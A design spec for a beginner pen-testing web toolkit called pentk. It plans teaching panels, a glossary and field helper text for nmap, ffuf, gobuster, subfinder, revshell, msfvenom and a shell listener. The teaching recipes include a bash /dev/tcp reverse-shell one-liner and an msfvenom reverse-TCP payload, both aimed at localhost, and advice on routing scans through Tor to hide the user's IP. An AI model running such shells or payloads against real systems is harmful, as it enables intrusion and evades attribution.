# pentk Plan 4 Spec — Teaching Panels, Glossary, Field-Level Help

**Date:** 2026-04-28

## Goal

Make pentk teach a beginner pen-tester while they use it, without forcing them to leave the toolkit to look anything up. Three changes:

1. Every tab gains a deeper "What does X do?" panel with a fixed 4-section structure.
2. A new "Glossary" tab provides a single index of tools + concepts.
3. Every form input gains always-visible helper text directly underneath.

Plus a small naming cleanup: the toolkit was rebuilt around Tor (replacing Privado) at the end of Plan 3 polish, so display strings that say "Privado" need to become provider-agnostic ("Proxy" / "Tor").

This is **content-heavy and code-light**. No new APIs, no new dependencies, no test infrastructure changes.

---

## Per-Tab Teaching Panel

### Anatomy

Each existing `<details>` block (or new one for tabs that don't yet have one) is rewritten to exactly four sub-sections in this order:

| # | Heading | Voice | Length budget |
|---|---|---|---|
| 1 | **What it does** | Plain, fast, definitional | 1–2 sentences (~30 words) |
| 2 | **When to use it** | Mentor-ish — workflow context | 2–3 sentences (~50 words) |
| 3 | **Reading the output** | Conversational, pointer-y | 3–5 bullets or 1 short paragraph (~80 words) |
| 4 | **Try this first** | Imperative recipe with literal values | Local + public option, ~5 lines total |

Total panel budget: ~150–200 words. Skimmable in 30 seconds.

### HTML structure

Inside each tab's existing (or new) `<details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">` block, the body becomes:

```html
<details class="bg-amber-50 border border-amber-200 rounded p-3 text-sm">
  <summary class="font-medium cursor-pointer py-2">What does <X> do?</summary>

  <h4 class="font-semibold mt-3 mb-1">What it does</h4>
  <p>...</p>

  <h4 class="font-semibold mt-3 mb-1">When to use it</h4>
  <p>...</p>

  <h4 class="font-semibold mt-3 mb-1">Reading the output</h4>
  <ul class="list-disc list-inside space-y-1"><li>...</li></ul>

  <h4 class="font-semibold mt-3 mb-1">Try this first</h4>
  <div class="space-y-2">
    <p><span class="font-medium">Local:</span> ...</p>
    <p><span class="font-medium">Public:</span> ...</p>
  </div>
</details>
```

Note `py-2` on the `<summary>` to give it a 44px-class tap target (closes a final-review suggestion from Plan 3).

### Coverage

All ten panes get a panel. Two have no existing panel and need one added (Dashboard, Engagements). Eight have an existing one-paragraph panel that gets rewritten.

| Pane | Panel state |
|---|---|
| Dashboard | NEW |
| Engagements | NEW |
| Run nmap | rewrite |
| Run ffuf | rewrite |
| Run gobuster | rewrite |
| Run whatweb | rewrite |
| Run subfinder | rewrite |
| Generate revshell | rewrite |
| Generate msfvenom | rewrite |
| Listener | rewrite |

### "Try this first" target catalog

Each tool's panel lists one Local option and one Public option. Local is always reachable. Public is realistic but Tor exits may be blocked by some.

| Tool | Local | Public |
|---|---|---|
| Egress check (Dashboard) | n/a — just hit Run | n/a |
| Engagements | Create one named `lab-1` | n/a |
| nmap | Target `127.0.0.1`, ports `8000` (the toolkit itself is listening) | Target `scanme.nmap.org` (explicitly authorized for nmap testing) |
| ffuf | In a WSL terminal, run `python3 -m http.server 9090`; ffuf URL `http://127.0.0.1:9090/FUZZ`; wordlist `/snap/seclists/current/Discovery/Web-Content/common.txt` | `http://example.com/FUZZ` with same wordlist |
| gobuster (dir) | same `python3 -m http.server 9090`; target `http://127.0.0.1:9090/`; same wordlist | `http://example.com/` |
| gobuster (dns) | n/a (DNS doesn't have a localhost analog) | Target `example.com`, wordlist `/snap/seclists/current/Discovery/DNS/subdomains-top1million-110000.txt` |
| whatweb | `http://127.0.0.1:8000` (the toolkit) | `https://example.com` |
| subfinder | n/a (passive OSINT — needs real domain) | Domain `hackerone.com` (lots of subdomains, fast result) |
| revshell | LHOST `127.0.0.1`, LPORT `4444` (use with local listener) | LHOST = your Tailscale IP shown above the field, LPORT `4444` |
| msfvenom | Payload `linux/x64/shell_reverse_tcp`, LHOST `127.0.0.1`, LPORT `4444`, filename `test.elf`, format `elf` | Same but LHOST = your Tailscale IP |
| Listener | LPORT `4444`, then run a one-liner `bash -i >& /dev/tcp/127.0.0.1/4444 0>&1` in another WSL terminal to test the catch | (no public option — listener is by definition local) |

A one-line "next step" mention of HackTheBox "Starting Point" appears in the Dashboard panel only (single point of mention, not repeated).

### Voice rules per section

- **What it does:** No analogies. No "imagine that…". Just the action and the artifact. e.g. nmap → "Sends a TCP connect attempt to each port on the target and reports which ones accepted the connection."
- **When to use it:** Mention the tool that comes BEFORE this one in a typical workflow, and the tool that comes AFTER. Builds the mental graph.
- **Reading the output:** Use the parsed-table column names that the actual GUI shows. Don't describe a hypothetical UI. Reference Plan 3's renderers ("Port" column, "Service" column).
- **Try this first:** Imperatives only. Show literal values. No "you might…" or "you could…".

### Workflow ordering reference

This is the canonical recon → exploit chain the panels reference. Each panel's "When to use it" should anchor against this graph:

```
1. Pick / define a target          → Engagements
2. Confirm proxy is up             → Dashboard (egress check)
3. Discover scope                  → subfinder (find subdomains, if applicable)
4. Map services on each host       → nmap
5. Enumerate web apps on those     → whatweb (fingerprint), ffuf / gobuster (find paths)
6. Pick an exploit (out of pentk)  →
7. Generate a payload              → revshell or msfvenom
8. Catch the callback              → Listener
```

---

## Glossary Tab (new)

### Location

Add an 11th tab button to the nav, last in order, labelled "Glossary". Same Tailwind classes as the other tabs (`tab-btn shrink-0 px-3 py-2 rounded font-medium`). Tab pane uses the same `data-pane="glossary"` pattern as the other panes.

### Content sections

The pane contains three sections in this order:

#### 1. Workflow at a glance

Reproduces the 8-step ordered list from the "Workflow ordering reference" above, formatted as `<ol>` with each item linking via `<button data-tab="X">` to the relevant tab. Tappable on phone → jumps to that tab.

#### 2. Tools

A `<table>` with three columns: Tool | Summary | Open. The "Open" column is a button that switches to that tab (same `data-tab="X"` pattern). The summary is one sentence — same phrasing as that tool's panel "What it does" first sentence (single source of truth: paste the same string).

| Tool | Summary | Open |
|---|---|---|
| nmap | (1-sentence summary from nmap panel) | → |
| ffuf | (1-sentence summary from ffuf panel) | → |
| gobuster | (1-sentence summary from gobuster panel) | → |
| whatweb | (1-sentence summary from whatweb panel) | → |
| subfinder | (1-sentence summary from subfinder panel) | → |
| revshell | (1-sentence summary from revshell panel) | → |
| msfvenom | (1-sentence summary from msfvenom panel) | → |
| Listener | (1-sentence summary from listener panel) | → |

#### 3. Concepts (alphabetical)

A `<dl>` of term + definition pairs. Each definition is 1–3 sentences, plain English.

| Term | Definition (gist) |
|---|---|
| **bind shell** | Opposite of a reverse shell. Target opens a port and waits; attacker connects in. Rare in pentk because most targets are behind firewalls that block inbound, which is why we mostly use reverse shells. |
| **egress** | The way a scan leaves your machine. `direct` = your real IP. `proxy` = via a SOCKS5 (Tor by default in pentk). |
| **engagement** | A scoped piece of work. One target, one box, or one network. All scans, hosts, and findings belong to an engagement so you can keep separate jobs separate. |
| **LHOST** | "Listening host." The IP your payload calls back to — i.e. your IP from the target's point of view. Auto-filled from Tailscale when available. |
| **LPORT** | "Listening port." The port your listener binds and the port your payload connects to. Must match between the listener and the payload. |
| **listener** | A program (in pentk's case `socat` plus a Unix-socket bridge) that binds a TCP port and waits for a reverse shell to connect in, then gives you an interactive terminal. |
| **payload** | A small program or script that, when run on the target, makes the target connect back to your listener. Generated by msfvenom or revshell. |
| **port** | A numeric label (1–65535) on a TCP/IP service. nmap finds which ports on a host are open, i.e. have something listening. |
| **proxy** | A relay between you and the target. Pentk uses SOCKS5 proxies. Tor is one. Mullvad/IVPN are others. The `egress=proxy` option routes scans through whatever proxy you have configured in `~/.pentk/config.toml`. |
| **recon** | "Reconnaissance." The pre-attack phase of finding out what's on the target — hosts, services, technologies, subdomains. nmap, ffuf, whatweb, subfinder all do recon. |
| **reverse shell** | A shell session where the target (the compromised box) connects out to you, instead of you connecting to the target. Useful because most targets sit behind firewalls that block inbound but allow outbound. |
| **scope** | What you're allowed to scan. Always confirm scope in writing before scanning anything you don't own. Scanning out of scope is illegal even in CTFs sometimes. |
| **service** | What a port is running. e.g. port 22 / SSH, port 80 / nginx 1.18.0. nmap's `-sV` flag (which pentk uses by default) tries to identify the service from how it talks. |
| **SOCKS5** | A network proxy protocol. The toolkit talks SOCKS5 to whatever proxy you configure. `socks5://host:port` or `socks5://user:pass@host:port` if it needs auth. |
| **Tor** | A free anonymity network. Each request goes through 3 random Tor relays before hitting the target. Pentk uses Tor's local SOCKS5 port (`127.0.0.1:9050`) by default. Slow for nmap, fine for HTTP. |
| **Tor exit node** | The third and last hop in a Tor circuit. The exit node is what the target sees as your IP. Many sites block known Tor exits. |

If a term appears in a panel's "What it does" or "Reading the output" section, link the first occurrence to its glossary entry via `<a href="#glossary-term-X">`. The glossary entries have `id="glossary-term-X"` anchors. The link uses `onclick="showTab('glossary')"` so tapping switches to the glossary tab AND scrolls to the anchor.

---

## Field-Level Helper Text

### Pattern

Every form input across all 10 tabs gets a `<span class="text-xs text-slate-500 block mt-0.5">…</span>` immediately after the input, inside the same `<label>` block. This pattern already exists in the nmap target field — generalize it to all fields.

Voice rule: ultra-terse. The label tells you WHAT the field is. The helper tells you WHY or HOW. ≤ 25 words per helper. Imperative mood.

### Catalog

Every input that needs helper text, by tab. Inputs that already have a helper (currently only nmap's target field) get rewritten to match the new shorter style.

#### Engagements
- **Name:** `One target, box, or network. e.g. "HTB-Lame" or "client-acme-jan26".`

#### Run nmap
- **Target (IP, hostname, or CIDR):** (rewrite existing) `Single host or network range. Public targets only with permission. Use 127.0.0.1 to test against your own machine.`
- **Ports (optional):** `Comma-separated (22,80,443) or range (1-1000). Blank = nmap's top 1000.`
- **Timing:** (existing dropdown — no helper needed; options self-describe)
- **Origin:** (existing dropdown — no helper needed)

#### Run ffuf
- **Target URL (must contain FUZZ):** `Full URL with FUZZ as the placeholder. ffuf swaps each wordlist entry into FUZZ.`
- **Wordlist path:** `Path to a .txt file, one entry per line. Try /snap/seclists/current/Discovery/Web-Content/common.txt.`
- **Extensions (optional):** `Comma-separated, no dots. ffuf appends each to every wordlist entry.`
- **Origin:** (no helper)

#### Run gobuster
- **Mode:** (dropdown; options self-describe)
- **Target:** `URL for dir/vhost (with trailing /), bare domain for dns.`
- **Wordlist path:** `Same kind as ffuf — .txt, one per line.`
- **Extensions:** `Only honored in dir mode. Comma-separated, no dots.`
- **Origin:** (no helper)

#### Run whatweb
- **Target URL:** `Full URL. whatweb checks one page at a time.`
- **Aggression:** (dropdown; options self-describe)
- **Origin:** (no helper)

#### Run subfinder
- **Domain (bare apex):** `Domain only — no http://, no path. e.g. "example.com".`

#### Generate revshell
- **Language:** (dropdown; options self-describe)
- **LHOST:** `Your callback IP. Auto-filled from Tailscale. Use 127.0.0.1 for local-only testing.`
- **LPORT:** `Any 1024-65535 that's free. Listener and payload must use the same number.`

#### Generate msfvenom
- **Payload type:** (dropdown; options self-describe)
- **Output format:** `Match the platform of the target. elf for Linux, exe for Windows, php for web shells, raw for shellcode.`
- **LHOST:** `Same meaning as in revshell. Auto-filled from Tailscale.`
- **LPORT:** `Same meaning as in revshell. Must match your listener LPORT.`
- **Output filename (basename only):** `No path separators. Lands at ~/.pentk/payloads/<engagement>/<filename>.`

#### Listener
- **LPORT:** `Port the listener binds. Set this BEFORE running the payload. Match the LPORT in your revshell or msfvenom output.`

---

## Naming Cleanup ("Privado" → Provider-Agnostic)

The toolkit was Privado-specific in Plan 1. Plan 3 polish + the brainstorm pivot to Tor make this stale. Plan 4 sweeps display strings only — the API/DB schema field is `egress` with values `direct` / `privado`, and changing those is breaking. Display strings only:

| Location | Current | New |
|---|---|---|
| Dashboard egress section description | "Confirms whether your Privado tunnel is up and hiding your real IP." | "Confirms whether your proxy (Tor by default) is up and hiding your real IP." |
| Dashboard banner: tunnel unreachable | "Privado tunnel unreachable. Scans set to \`privado\` egress will refuse to run." | "Proxy unreachable. Scans set to proxy egress will refuse to run." |
| Dashboard banner: tunnel leaks | "TUNNEL BROKEN — direct and Privado IPs match." | "TUNNEL BROKEN — direct and proxy IPs match." |
| Dashboard banner: ok | "Privado OK. Target sees \${privado_ip}…" | "Proxy OK. Target sees \${privado_ip}…" |
| Dashboard result rows | `Direct IP: …` / `Privado IP: …` | `Direct IP: …` / `Proxy IP: …` |
| Origin dropdown options (every scan form) | `Privado SOCKS5 (your IP hidden)` | `Tor / SOCKS5 (your IP hidden)` |
| Subfinder note | (n/a — subfinder is direct-only) | unchanged |

The string changes touch:
- `src/pentk_runner/egress_check.py` (banner-string functions) — server-side strings displayed by the Dashboard
- `src/pentk_web/static/index.html` (all `<option value="privado">…</option>` text)
- `src/pentk_web/static/app.js` (the egress-result rendering — the `<div class="text-sm">Privado IP: …</div>` line)

The Pydantic field name and DB column stay `privado`. Plan 5 (later) can do the rename across the type system if the user wants — too invasive for this plan.

---

## Implementation Surface (file changes)

### Touched
- `src/pentk_web/static/index.html` — biggest change. ~10 panel rewrites + 1 new glossary section + 1 new tab button + ~20 helper-text spans + ~6 string swaps for egress relabel. Estimated +400-500 lines.
- `src/pentk_web/static/app.js` — minor: 2 lines updated in the egress check renderer for the "Privado IP" → "Proxy IP" string. The glossary tab needs no JS (`showTab` already handles arbitrary tab names because tab visibility is data-driven).
- `src/pentk_runner/egress_check.py` — 4 banner-string updates inside `EgressCheckResult.banner()`. Existing tests at `tests/test_egress_check.py` (or similar) will need string updates.

### Not touched
- API routes
- DB schema
- Wrapper code (`src/pentk_runner/tools/*.py`)
- Test infrastructure
- `requirements.txt` / `pyproject.toml`
- Any package management

### Test impact
- Pure-content additions need no automated tests. Self-review pass after writing all 10 panels.
- The ~4 banner-string changes in `egress_check.py` will break ~4 existing test assertions. Update assertion strings to match. This is the only test work.

---

## Out of Scope

These were considered and explicitly deferred:

- **Bug 21 (vendor Tailwind locally)** — separate plan if/when offline-friendly is needed.
- **The Plan 3 final-review suggestions** (fold `#scan-form` into `wireToolForm`, drop redundant `engagement_id` lines in 6 buildBody callbacks, defensive `scan.tool == "msfvenom"` check in payload route) — left for a Plan 4.5 cleanup pass or fold into a future task.
- **Renaming the `egress` enum from `privado` to `proxy` in API + DB** — too invasive; would need a migration. Display strings only in Plan 4.
- **Interactive tooltips / help icons** — chose always-visible helper text instead.
- **Per-tool screenshots** — go stale, maintenance burden.
- **Internationalization** — single language (English) for now.
- **Dark mode for panels** — Tailwind already supports it via `dark:` variants; not a Plan 4 concern.

---

## Self-Review Pass Plan

After all panels + glossary + helpers are written, do one pass with these checks:

1. **Voice consistency** — open any 3 panels at random; do all 4 sections sound like the same writer? No abrupt tone shifts.
2. **Cross-references** — every term that appears in a panel and is also in the glossary should link to the glossary on first occurrence per panel.
3. **"Try this first" works** — actually run each Local example end-to-end on phone. If the recipe doesn't produce visible findings, fix the recipe.
4. **Helper text length** — every helper ≤ 25 words. Trim the offenders.
5. **No "Privado" left in user-visible strings** — `grep -i privado src/pentk_web/static/*.html src/pentk_web/static/*.js src/pentk_runner/egress_check.py` returns matches only in code-internal field names (`egress="privado"` value, `data.privado_ip` JSON field), not in display text.
6. **Tab order on phone** — confirm horizontal scroll still reaches all 11 tabs (Glossary as the new last one).

---

## Risks

- **Content drift** — the glossary's tool-summaries duplicate each panel's "What it does" first sentence. If one updates and the other doesn't they fall out of sync. Mitigation: a one-line code comment in index.html flags the duplication and asks readers to update both.
- **Helper text becomes noise** — 20 always-visible grey hints could feel cluttered. Mitigation: ≤ 25 words each; if it feels heavy in browser testing, scale back the longest ones.
- **Glossary scope creep** — temptation to add every term ever. Cap at the 16 listed above for this plan; new entries need a real reference from a panel.
